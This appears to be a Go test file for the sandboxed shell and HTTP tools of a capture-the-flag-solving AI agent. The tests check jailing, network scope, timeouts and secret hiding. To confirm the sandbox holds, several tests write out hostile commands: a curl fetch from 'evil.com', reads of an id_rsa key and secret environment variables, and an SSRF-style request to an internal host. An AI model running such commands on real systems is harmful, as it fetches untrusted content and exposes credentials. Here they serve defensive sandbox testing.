package tools

import (
	"context"
	"encoding/json"
	"errors"
	"io"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"osm/internal/scope"
)

func newTools(t *testing.T, net bool) *Tools {
	t.Helper()
	if !JailWorks() {
		t.Skip("bubblewrap not usable here")
	}
	sc, _ := scope.Parse("127.0.0.0/8,::1,localhost")
	dir := t.TempDir()
	os.WriteFile(filepath.Join(dir, "cipher.txt"), []byte("T1NNe2luX3RoZV9ib3h9\n"), 0o644)
	return &Tools{Box: Box{Dir: dir, Home: t.TempDir(), Net: net, Timeout: 10 * time.Second}, Scope: sc}
}

func call(t *Tools, name string, args map[string]string) Result {
	b, _ := json.Marshal(args)
	return t.Call(context.Background(), name, string(b))
}

func TestSchemasAreTheTrainedOnes(t *testing.T) {
	var s []struct {
		Function struct{ Name, Description string } `json:"function"`
	}
	if err := json.Unmarshal(Schemas, &s); err != nil {
		t.Fatal(err)
	}
	if len(s) != 2 || s[0].Function.Name != "run_shell" || s[1].Function.Name != "http_request" { // no RAG for now: search_kb dropped
		t.Fatalf("tool set: %+v", s)
	}
	if s[0].Function.Description != "Run a bash command in the challenge box (working dir /chal) and return its output" {
		t.Fatalf("description reworded: %q", s[0].Function.Description)
	}
	if !strings.HasPrefix(string(Schemas), `[{"type": "function", "function": {"name": "run_shell", "description"`) {
		t.Fatalf("key order/spacing differs from osm/agent_tools.py: %.80s", Schemas)
	}
}

func TestShellRunsInTheChallengeDir(t *testing.T) {
	tl := newTools(t, false)
	r := call(tl, "run_shell", map[string]string{"command": "base64 -d cipher.txt"})
	if r.Out != "OSM{in_the_box}" || !r.Ran || r.Input != "base64 -d cipher.txt" {
		t.Fatalf("got %+v", r)
	}
}

func TestJailWritesOnlyInItsDir(t *testing.T) {
	tl := newTools(t, false)
	if r := call(tl, "run_shell", map[string]string{"command": "echo hi > new.txt && cat new.txt"}); r.Out != "hi" {
		t.Fatalf("write in dir: %+v", r)
	}
	home, _ := os.UserHomeDir()
	victim := filepath.Join(home, ".osm_jail_test_should_not_exist")
	r := call(tl, "run_shell", map[string]string{"command": "touch " + victim})
	if _, err := os.Stat(victim); err == nil {
		os.Remove(victim)
		t.Fatalf("jail let a write through outside its dir: %+v", r)
	}
}

func TestHiddenPathsAreNotReadable(t *testing.T) {
	// stored solves (run records, the flag memory file) must not be readable as "evidence"
	tl := newTools(t, false)
	runs := t.TempDir()
	os.WriteFile(filepath.Join(runs, "state.json"), []byte("OSM{old_solve}"), 0o600)
	flags := filepath.Join(t.TempDir(), "flags.json")
	os.WriteFile(flags, []byte("OSM{remembered}"), 0o600)
	work := filepath.Join(runs, "work") // a web task's scratch dir lives inside the run folder
	os.Mkdir(work, 0o700)
	tl.Box.Dir, tl.Box.Hide = work, []string{runs, flags, filepath.Join(runs, "missing")}
	r := call(tl, "run_shell", map[string]string{"command": "cat ../state.json " + flags + "; echo ok > here.txt && cat here.txt"})
	if strings.Contains(r.Out, "OSM{") || !strings.HasSuffix(r.Out, "ok") {
		t.Fatalf("hidden paths leaked or the dir broke: %q", r.Out)
	}
}

func TestNoNetworkUnlessAsked(t *testing.T) {
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) { w.Write([]byte("reached")) }))
	defer srv.Close()
	tl := newTools(t, false)
	if r := call(tl, "run_shell", map[string]string{"command": "curl -s -m 3 " + srv.URL}); strings.Contains(r.Out, "reached") {
		t.Fatalf("jail without Net reached the host: %q", r.Out)
	}
	tl.Box.Net = true
	if r := call(tl, "run_shell", map[string]string{"command": "curl -s -m 3 " + srv.URL}); r.Out != "reached" {
		t.Fatalf("jail with Net can't reach the host's loopback: %q", r.Out)
	}
}

func TestEmptyOutputShowsExitCode(t *testing.T) {
	tl := newTools(t, false)
	if r := call(tl, "run_shell", map[string]string{"command": "false"}); r.Out != "(exit code 1, no output)" {
		t.Fatalf("got %q", r.Out)
	}
}

func TestLongOutputIsTruncated(t *testing.T) {
	tl := newTools(t, false)
	r := call(tl, "run_shell", map[string]string{"command": "head -c 5000 /dev/zero | tr '\\0' a"})
	if !strings.HasSuffix(r.Out, "\n... [2000 more chars truncated]") || !strings.HasPrefix(r.Out, strings.Repeat("a", MaxOut)) {
		t.Fatalf("got %d chars: %q", len(r.Out), r.Out[len(r.Out)-40:])
	}
}

func TestTimeoutKillsThePipeline(t *testing.T) {
	tl := newTools(t, false)
	tl.Box.Timeout = time.Second
	t0 := time.Now()
	r := call(tl, "run_shell", map[string]string{"command": "echo started; sleep 30 | cat"})
	if time.Since(t0) > 5*time.Second || !strings.Contains(r.Out, "timed out after 1s") || !strings.HasPrefix(r.Out, "started") {
		t.Fatalf("took %v, got %q", time.Since(t0), r.Out)
	}
}

func TestScopeBlocksBeforeRunning(t *testing.T) {
	tl := newTools(t, false)
	r := call(tl, "run_shell", map[string]string{"command": "curl -s evil.com > fetched.txt"})
	if r.Ran || r.Blocked == "" || !strings.HasPrefix(r.Out, "(not run: blocked by scope") {
		t.Fatalf("got %+v", r)
	}
	if _, err := os.Stat(filepath.Join(tl.Box.Dir, "fetched.txt")); err == nil {
		t.Fatal("command ran despite the block")
	}
	if r := call(tl, "http_request", map[string]string{"method": "GET", "url": "http://10.0.0.1/", "body": ""}); r.Ran || r.Blocked == "" {
		t.Fatalf("http_request out of scope: %+v", r)
	}
}

func TestHTTPRequest(t *testing.T) {
	var gotBody string
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		b, _ := io.ReadAll(r.Body)
		gotBody = r.Method + " " + string(b)
		w.Header().Set("X-Clue", "yes")
		w.WriteHeader(403)
		w.Write([]byte("forbidden page"))
	}))
	defer srv.Close()
	tl := newTools(t, true)
	r := call(tl, "http_request", map[string]string{"method": "post", "url": srv.URL + "/login", "body": "user=admin"})
	if !r.Ran || !strings.HasPrefix(r.Out, "HTTP/1.1 403") || !strings.Contains(r.Out, "X-Clue: yes") || !strings.HasSuffix(r.Out, "forbidden page") {
		t.Fatalf("got %+v", r)
	}
	if gotBody != "POST user=admin" {
		t.Fatalf("server saw %q", gotBody)
	}
}

func TestBadCalls(t *testing.T) {
	tl := newTools(t, false)
	if r := tl.Call(context.Background(), "nmap_scan", `{}`); r.Out != "unknown tool 'nmap_scan'; available: run_shell, http_request" {
		t.Fatalf("unknown tool: %q", r.Out)
	}
	if r := tl.Call(context.Background(), "run_shell", `["ls"]`); r.Out != "arguments must be a JSON object" || r.Ran {
		t.Fatalf("bad args: %+v", r)
	}
}

func TestTextCalls(t *testing.T) {
	cs := TextCalls("x <tool_call>\n{\"name\": \"run_shell\", \"arguments\": {\"command\": \"ls\"}}\n</tool_call>" +
		"<tool_call><function=http_request>\n<parameter=url>\nhttp://127.0.0.1:8000/\n</parameter>\n</function></tool_call>" +
		"<tool_call>{broken</tool_call>")
	if len(cs) != 3 || cs[0].Name != "run_shell" || cs[0].Args != `{"command":"ls"}` ||
		cs[1].Name != "http_request" || cs[1].Args != `{"url":"http://127.0.0.1:8000/"}` || cs[2].Err == "" {
		t.Fatalf("got %+v", cs)
	}
}

func TestSchemaNamesTheRealWorkingDir(t *testing.T) {
	tl := &Tools{Box: Box{Dir: "/tmp/work"}}
	s := string(tl.Schema())
	if !strings.Contains(s, "(working dir /tmp/work)") || strings.Contains(s, "/chal") {
		t.Fatalf("schema: %s", s)
	}
	if !strings.Contains(string(Schemas), "(working dir /chal)") {
		t.Fatal("the trained schema text itself must stay verbatim")
	}
}

func TestJailSeesNoSecrets(t *testing.T) {
	// a home with a key, a tool folder on $PATH and the jail's own folders inside it (as ~/.osm_ctf_home is)
	home := t.TempDir()
	os.WriteFile(filepath.Join(home, "id_rsa"), []byte("SECRET-KEY"), 0o600)
	bin := filepath.Join(home, "bin")
	os.Mkdir(bin, 0o700)
	os.WriteFile(filepath.Join(bin, "helper"), []byte("#!/bin/sh\necho helper-ran\n"), 0o700)
	work, jailHome := filepath.Join(home, "chal"), filepath.Join(home, "jail")
	os.Mkdir(work, 0o700)
	os.Mkdir(jailHome, 0o700)
	t.Setenv("FAKE_API_KEY", "sk-should-not-leak")
	t.Setenv("SSH_AUTH_SOCK", "/run/user/1/agent.sock")
	tl := newTools(t, false)
	tl.Box = Box{Dir: work, Home: jailHome, Hide: []string{home}, Show: []string{bin}, Env: []string{"PYTHONUSERBASE=/u/.local"}, Timeout: 10 * time.Second}
	r := call(tl, "run_shell", map[string]string{"command": "cat " + home + "/id_rsa; echo key=$FAKE_API_KEY sock=$SSH_AUTH_SOCK home=$HOME pub=$PYTHONUSERBASE; " +
		bin + "/helper; echo w > out.txt && cat out.txt"})
	for _, leak := range []string{"SECRET-KEY", "sk-should-not-leak", "agent.sock"} {
		if strings.Contains(r.Out, leak) {
			t.Fatalf("%s visible in the jail: %q", leak, r.Out)
		}
	}
	for _, want := range []string{"helper-ran", "home=" + jailHome, "pub=/u/.local", "\nw"} {
		if !strings.Contains(r.Out, want) {
			t.Fatalf("missing %q (tool folder, jail home or work folder broke): %q", want, r.Out)
		}
	}
}

func TestLongOutputIsSavedWhole(t *testing.T) {
	tl := newTools(t, false)
	tl.Box.Spill = filepath.Join(tl.Box.Home, "out")
	os.Mkdir(tl.Box.Spill, 0o700)
	r := call(tl, "run_shell", map[string]string{"command": "seq 1 5000"})
	_, path, ok := strings.Cut(r.Out, "; all of it: ")
	if !strings.Contains(r.Out, "more chars truncated") || !ok {
		t.Fatalf("no saved-output note: %q", r.Out[max(0, len(r.Out)-200):])
	}
	path = strings.TrimSuffix(path, "]")
	if b, err := os.ReadFile(path); err != nil || !strings.HasSuffix(strings.TrimSpace(string(b)), "\n5000") {
		t.Fatalf("saved file %s: %v", path, err)
	}
	if r := call(tl, "run_shell", map[string]string{"command": "tail -1 " + path}); r.Out != "5000" {
		t.Fatalf("the jail can't read the saved output: %q", r.Out)
	}
}

func TestHTTPToolOnlyWithNetwork(t *testing.T) {
	file := string((&Tools{Box: Box{Dir: "/chal"}}).Schema())
	if strings.Contains(file, "http_request") || !strings.Contains(file, "run_shell") || !json.Valid([]byte(file)) {
		t.Fatalf("a file job's tools: %s", file)
	}
	if web := (&Tools{Box: Box{Dir: "/chal", Net: true}}).Schema(); string(web) != string(Schemas) {
		t.Fatalf("a web job must get the trained tools byte for byte: %s", web)
	}
}

// The model hears of the time limit before a command runs into it.
func TestSchemaNamesTheTimeLimit(t *testing.T) {
	s := (&Tools{Box: Box{Dir: "/chal", Net: true, Timeout: 90 * time.Second}}).Schema()
	if !json.Valid(s) || !strings.Contains(string(s), "killed after 90 s") {
		t.Fatalf("%s", s)
	}
}

// liveBuf records what Box.Run streams, and when it was opened and closed.
type liveBuf struct {
	b              strings.Builder
	opened, closed bool
}

func (l *liveBuf) Close() error { l.closed = true; return nil }

// A command's output streams to the live writer as it comes (the first line before the command ends), the
// writer is closed at the end, and the exit code and run time come back with the result.
func TestRunStreamsLiveAndReportsExit(t *testing.T) {
	tl := newTools(t, false)
	lb := &liveBuf{}
	firstSeen := make(chan string, 1)
	ctx := WithLive(context.Background(), func() io.WriteCloser {
		lb.opened = true
		return writerFunc(func(p []byte) {
			lb.b.Write(p)
			select {
			case firstSeen <- lb.b.String():
			default:
			}
		}, lb)
	})
	done := make(chan Result, 1)
	go func() {
		b, _ := json.Marshal(map[string]string{"command": "echo first; sleep 0.5; echo second; exit 3"})
		done <- tl.Call(ctx, "run_shell", string(b))
	}()
	select {
	case got := <-firstSeen:
		if !strings.Contains(got, "first") || strings.Contains(got, "second") {
			t.Fatalf("first live write: %q", got)
		}
	case <-time.After(5 * time.Second):
		t.Fatal("no live output while the command ran")
	}
	r := <-done
	if !lb.opened || !lb.closed || lb.b.String() != "first\nsecond\n" || r.Out != "first\nsecond" {
		t.Fatalf("opened %v closed %v live %q out %q", lb.opened, lb.closed, lb.b.String(), r.Out)
	}
	if !r.Ran || r.Exit != 3 || r.Took < 400*time.Millisecond {
		t.Fatalf("ran %v exit %d took %v", r.Ran, r.Exit, r.Took)
	}
	if r := call(tl, "run_shell", map[string]string{"command": "true"}); r.Exit != 0 || !r.Ran { // no live writer: still fine
		t.Fatalf("plain run: %+v", r)
	}
}

type funcWriter struct {
	f func([]byte)
	c io.Closer
}

func (w funcWriter) Write(p []byte) (int, error) { w.f(p); return len(p), nil }
func (w funcWriter) Close() error                { return w.c.Close() }

func writerFunc(f func([]byte), c io.Closer) io.WriteCloser { return funcWriter{f, c} }

// Every playbook and lesson shipped in the repo (agent/skills, agent/lessons; setup.sh installs them) loads: a
// valid folder name and a one-line description the agent can pick it by.
func TestBundledPlaybooksLoad(t *testing.T) {
	for dir, least := range map[string]int{"../../skills": 80, "../../lessons": 2} {
		sk := Skills(dir)
		if len(sk) < least {
			t.Fatalf("%s: %d playbooks, want at least %d", dir, len(sk), least)
		}
		for _, s := range sk {
			if len(s.Desc) < 20 || strings.HasPrefix(s.Desc, ">") || strings.HasPrefix(s.Desc, "|") || strings.HasPrefix(s.Desc, "#") {
				t.Errorf("%s/%s: description %q", dir, s.Name, s.Desc)
			}
		}
	}
}

// A long playbook loads its first 4000 chars and says where the rest is (the folder is readable in the box);
// the list cuts each description to 120 chars.
func TestLongPlaybookSaysWhereTheRestIs(t *testing.T) {
	dir := t.TempDir()
	os.MkdirAll(filepath.Join(dir, "big"), 0o755)
	os.WriteFile(filepath.Join(dir, "big", "SKILL.md"), []byte("---\ndescription: "+strings.Repeat("d", 200)+"\n---\n"+strings.Repeat("x", 9000)), 0o644)
	x := &Tools{Extra: &Extra{Skills: dir, Lessons: t.TempDir()}}
	out, ok := x.playbook("big")
	if !ok || !strings.Contains(out, "(the first 4000 of 9") || !strings.Contains(out, filepath.Join(dir, "big", "SKILL.md")+" for the rest)") {
		t.Fatalf("long playbook: %.200s … %s", out, out[len(out)-120:])
	}
	if l, _ := x.playbook("playbooks"); l != "big: "+strings.Repeat("d", 119)+"…" {
		t.Fatalf("list: %q", l)
	}
}

// A command can leave a link where osm writes next: the file it points to stays as it was.
func TestPlaceFollowsNoLink(t *testing.T) {
	b, mine := Box{Home: t.TempDir()}, filepath.Join(t.TempDir(), "mine")
	os.WriteFile(mine, []byte("mine"), 0o644)
	os.Symlink(mine, filepath.Join(b.Home, "words.txt"))
	if err := Place(b.Home, "words.txt", "new"); err != nil {
		t.Fatal(err)
	}
	if old, _ := os.ReadFile(mine); string(old) != "mine" {
		t.Errorf("written through the link: %s", old)
	}
	if now, _ := os.ReadFile(filepath.Join(b.Home, "words.txt")); string(now) != "new" {
		t.Errorf("not placed: %s", now)
	}
}

func TestShellRefusalNamesTheWayForAValue(t *testing.T) {
	sc, _ := scope.Parse("127.0.0.1")
	tl := &Tools{Box: Box{Dir: t.TempDir(), Net: true}, Scope: sc}
	ask := func(cmd string) string {
		b, _ := json.Marshal(map[string]string{"command": cmd})
		r := tl.Call(context.Background(), "run_shell", string(b))
		if r.Ran || r.Blocked == "" {
			t.Fatalf("%s ran", cmd)
		}
		return r.Out
	}
	if out := ask("curl -G http://127.0.0.1:8000/fetch --data-urlencode url=http://internal/"); !strings.Contains(out, "http_request") {
		t.Fatal(out)
	}
	if out := ask("curl http://internal/"); strings.Contains(out, "http_request") {
		t.Fatal("the address is the target itself: " + out)
	}
	// and both ways are open
	u := "http://127.0.0.1:8000/fetch?url=http://internal/"
	if err := errors.Join(sc.CheckURL(u), sc.CheckCommand("curl '"+u+"'")); err != nil {
		t.Fatal(err)
	}
}

// A script that runs out of time has printed something by then, and the model should see it.
func TestTimeoutKeepsWhatAScriptPrinted(t *testing.T) {
	tl := newTools(t, false)
	tl.Box.Timeout = 3 * time.Second
	r := call(tl, "run_shell", map[string]string{"command": `python3 -c 'import time; print("the first answer"); time.sleep(30)' | cat`})
	if !strings.HasPrefix(r.Out, "the first answer") || !strings.Contains(r.Out, "xargs -P") {
		t.Fatal(r.Out)
	}
}

func TestHTTPRequestNamesTheBodysType(t *testing.T) {
	if NetJailWorks() != nil {
		t.Skip("the network sandbox is not usable here")
	}
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) { io.WriteString(w, "got "+r.Header.Get("Content-Type")) }))
	defer srv.Close()
	sc, _ := scope.Parse("127.0.0.1")
	tl := newTools(t, true)
	tl.Scope = sc
	for body, want := range map[string]string{`{"user":"a"}`: "got application/json", "user=a": "got application/x-www-form-urlencoded"} {
		if r := call(tl, "http_request", map[string]string{"method": "POST", "url": srv.URL, "body": body}); !strings.Contains(r.Out, want) {
			t.Fatalf("%s: %s", body, r.Out)
		}
	}
}
